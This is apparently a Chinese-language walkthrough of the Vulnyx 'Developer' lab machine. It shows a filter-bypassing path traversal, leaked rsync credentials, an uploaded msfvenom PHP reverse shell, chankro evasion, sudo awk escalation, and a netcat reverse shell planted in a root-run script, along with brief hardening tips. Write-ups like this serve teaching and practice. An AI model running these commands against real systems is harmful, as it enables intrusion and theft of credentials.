---
date: 2024-11-09T10:20:40+08:00
title : 'Vulnyx-Developer'
categories:
  - Target Machine
tags:
  - vulnyx
---

```text
$ gobuster dir -u http://192.168.0.140 --wordlist=/usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -x php,zip,txt,sql,db,bak
/assets               (Status: 301) [Size: 315] [--> http://192.168.0.140/assets/]

http://192.168.0.140/pagecontact.php?page=contact.html
```

可以看到这个形式我们很感兴趣，我们尝试一下文件包含

```text
http://192.168.0.140/pagecontact.php?page=../../../../../etc/passwd
```

页面的是空白的

尝试绕过一下

```text
$ curl http://192.168.0.140/pagecontact.php?page=....//....//....//....//....//....//....//etc/passwd
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
games:x:5:60:games:/usr/games:/usr/sbin/nologin
man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
mail:x:8:8:mail:/var/mail:/usr/sbin/nologin
news:x:9:9:news:/var/spool/news:/usr/sbin/nologin
uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin
proxy:x:13:13:proxy:/bin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
backup:x:34:34:backup:/var/backups:/usr/sbin/nologin
list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin
irc:x:39:39:ircd:/run/ircd:/usr/sbin/nologin
gnats:x:41:41:Gnats Bug-Reporting System (admin):/var/lib/gnats:/usr/sbin/nologin
nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin
_apt:x:100:65534::/nonexistent:/usr/sbin/nologin
systemd-network:x:101:102:systemd Network Management,,,:/run/systemd:/usr/sbin/nologin
systemd-resolve:x:102:103:systemd Resolver,,,:/run/systemd:/usr/sbin/nologin
messagebus:x:103:109::/nonexistent:/usr/sbin/nologin
systemd-timesync:x:104:110:systemd Time Synchronization,,,:/run/systemd:/usr/sbin/nologin
sshd:x:105:65534::/run/sshd:/usr/sbin/nologin
systemd-coredump:x:999:999:systemd Core Dumper:/:/usr/sbin/nologin
mike:x:1001:1001::/home/mike:/bin/bash
james:x:1002:1002::/home/james:/bin/bash
dev:x:1000:1000::/home/dev:/bin/bash

page=....//....//....//....//....//....//....//etc/passwd
```

这个能成功的原因是：

1.很多过滤器只检查 ../ 这种标准模式

2.当系统处理 ....// 这种路径时，可能会先把多余的点和斜杠合并处理，最终仍然可以回溯到上级目录

这是一个常见的过滤器绕过技术

为了防止这类攻击，建议：

1.使用 realpath() 获取规范化的真实路径

2.严格限制允许访问的目录范围

3.对所有路径穿越的变体进行检查

4.使用白名单方式验证文件

5.配置好PHP的 open_basedir 限制

```text
$ curl http://192.168.0.140/pagecontact.php?page=....//....//....//....//....//....//....//proc/net/tcp
  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode
   0: 00000000:0369 00000000:0000 0A 00000000:00000000 00:00000000 00000000     0        0 11587 1 00000000e7409d3b 100 0 0 10 0
   1: 00000000:0016 00000000:0000 0A 00000000:00000000 00:00000000 00000000     0        0 11608 1 0000000085369f92 100 0 0 10 0
```

转10进制之后可以知道应该是开了873，22端口，但是873端口是关闭的

其实这里还有一个思路，对于内网渗透的环境来说，ipv6我们也应该是扫描一遍的。

```text
$ ping6 -I eth2 -c 5 ff02::1
ping6: Warning: IPv6 link-local address on ICMP datagram socket may require ifname or scope-id => use: address%<ifname|scope-id>
ping6: Warning: source address might be selected on device other than: eth2
PING ff02::1 (ff02::1) from :: eth2: 56 data bytes
64 bytes from fe80::20c:29ff:fe7d:fd88%eth2: icmp_seq=1 ttl=64 time=0.201 ms
64 bytes from fe80::a00:27ff:fea6:6dd0%eth2: icmp_seq=1 ttl=64 time=1.53 ms

$ nmap -6 fe80::a00:27ff:fea6:6dd0%eth2
Starting Nmap 7.94SVN ( https://nmap.org ) at 2024-11-08 22:09 EST
Nmap scan report for fe80::a00:27ff:fea6:6dd0
Host is up (0.00053s latency).
Not shown: 997 closed tcp ports (reset)
PORT    STATE SERVICE
22/tcp  open  ssh
80/tcp  open  http
873/tcp open  rsync
MAC Address: 08:00:27:A6:6D:D0 (Oracle VirtualBox virtual NIC)
```

可以看到这里开启了873的端口

看一下配置文件

```text
$ curl http://192.168.0.140/pagecontact.php?page=....//....//....//....//....//....//....//etc/rsyncd.conf
motd file = /etc/Rsyncd.motd
lock file = /var/run/Rsync.lock
log file = /var/log/Rsyncd.log
pid file = /var/run/Rsyncd.pid
[developer_resource]
path = /var/www/html/rsync_uploads
comment = developer_resource
uid = 0
gid = 0
read only = no
list = no
auth users = dev
secrets file = /etc/rsyncd.secrets
```

我们上传的文件在 /var/www/html/rsync_uploads 目录下

```text
$ curl http://192.168.0.140/pagecontact.php?page=....//....//....//....//....//....//....//etc/rsyncd.secrets
dev:d3vs3cur3p4ss

$ msfvenom -p php/meterpreter_reverse_tcp LHOST=192.168.0.185 LPORT=1234 -f raw -o shell.php

$ rsync -av php/shell.php --ipv6 rsync://dev@[fe80::a00:27ff:fede:5cad%eth2]/developer_resource/shell.php
Password: d3vs3cur3p4ss
sending incremental file list
shell.php

sent 35,043 bytes  received 35 bytes  845.25 bytes/sec
total size is 34,926  speedup is 1.00
```

静默请求URL内容

```text
$ curl -s http://192.168.0.112/rsync_uploads/shell.php
```

弹回来的shell并不能正常执行命令，所以应该是一部分php的函数被过滤了，尝试进行使用一些工具

ant的马不能用

```text
$ curl http://192.168.0.112/rsync_uploads/a3.php?password=1234&cmd=id
[1] 4110997

[1]  + done       curl http://192.168.0.112/rsync_uploads/a3.php?password=1234
```

chankro.py是一个用来填充php，去绕过检测的

```text
$ python2 chankro.py --arch 64 --input shell.sh --output ok.php --path .

$ curl -s http://192.168.0.112/rsync_uploads/ok.php
$ nc -lvnp 1234
listening on [any] 1234 ...
connect to [192.168.0.185] from (UNKNOWN) [192.168.0.112] 46040
bash: cannot set terminal process group (448): Inappropriate ioctl for device
bash: no job control in this shell
dev@developer:/home/dev$ sudo -l
Matching Defaults entries for dev on developer:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin

User dev may run the following commands on developer:
    (mike) NOPASSWD: /usr/bin/awk

dev@developer:/home/dev$ sudo -u mike awk 'BEGIN {system("/bin/sh")}'
id
uid=1001(mike) gid=1001(mike) groups=1001(mike)

mike@developer:~$ id
uid=1001(mike) gid=1001(mike) groups=1001(mike)
mike@developer:~$ cat user.txt
35ebf8232ad5f09adafd4856087b834b

mike@developer:/home$ LFILE=/home/james/.ssh/id_rsa
mike@developer:/home$ sudo -u james base64 "$LFILE" | base64 --decode
base64: /home/james/.ssh/id_rsa: No such file or directory

mike@developer:/home$ LFILE=/home/james/.bash_history
mike@developer:/home$ sudo -u james base64 "$LFILE" | base64 --decode
passwd james
j4m3$B1GM@n
j4m3$B1GM@n
exit

mike@developer:/home$ su james
Password: j4m3$B1GM@n

james@developer:/home$ id
uid=1002(james) gid=1002(james) grupos=1002(james)
james@developer:/home$ sudo -l

We trust you have received the usual lecture from the local System
Administrator. It usually boils down to these three things:

    #1) Respect the privacy of others.
    #2) Think before you type.
    #3) With great power comes great responsibility.

[sudo] password for james:

Sorry, user james may not run sudo on developer.

james@developer:~$ cat task.sh
#!/bin/bash

function check_pts(){
  /usr/bin/w --no-header james | /usr/bin/awk '{print $2}' | /usr/bin/cut -d "/" -f 2 | /usr/bin/grep "5"
if [ "$(echo $?)" == "0" ]; then
  /usr/bin/cat /root/.ssh/id_rsa >/dev/pts/5
  exit 0
else
  exit 1
fi
}

check_pts
james@developer:~$ ls -la
total 32
drwx------ 3 james james 4096 abr 29  2023 .
drwxr-xr-x 5 root  root  4096 abr 29  2023 ..
-rw------- 1 james james   42 abr 29  2023 .bash_history
-rw------- 1 james james  220 mar 27  2022 .bash_logout
-rw------- 1 james james 3526 mar 27  2022 .bashrc
drwxr-xr-x 3 james james 4096 abr 29  2023 .local
-rw------- 1 james james  807 mar 27  2022 .profile
-rwx---r-- 1 root  root   258 abr 29  2023 task.sh

james@developer:~$ ls -la
total 36
drwx------ 4 james james 4096 nov  9 09:05 .
drwxr-xr-x 5 root  root  4096 abr 29  2023 ..
-rw------- 1 james james   42 abr 29  2023 .bash_history
-rw------- 1 james james  220 mar 27  2022 .bash_logout
-rw------- 1 james james 3526 mar 27  2022 .bashrc
drwxr-xr-x 3 james james 4096 abr 29  2023 .local
-rw------- 1 james james  807 mar 27  2022 .profile
-rwx---r-- 1 root  root   258 abr 29  2023 task.sh

james@developer:~$ cat task.sh
#!/bin/bash

function check_pts(){
  /usr/bin/w --no-header james | /usr/bin/awk '{print $2}' | /usr/bin/cut -d "/" -f 2 | /usr/bin/grep "5"
if [ "$(echo $?)" == "0" ]; then
  /usr/bin/cat /root/.ssh/id_rsa >/dev/pts/5
  exit 0
else
  exit 1
fi
}

check_pts
```

linux基础，权限继承，家目录中的文件我们可以删除

然后新建task.sh

写入

```text
james@developer:~$ cat task.sh
#!/bin/bash
nc 192.168.0.185 2333 -e /bin/bash

$ nc -lvnp 2333
listening on [any] 2333 ...
connect to [192.168.0.185] from (UNKNOWN) [192.168.0.112] 54930
id
uid=0(root) gid=0(root) grupos=0(root)

root@developer:~# cat root.txt
cat root.txt
c0ab61161c8aca53480a82769b4781f3
```

之后，云哥告诉我这个方案是一个简单的方案

这个脚本 tash.sh 实际上是在看你登录的shell数

所以可以登录五个ssh的terminal，第五个就会得到root的id_rsa

就可以登录了
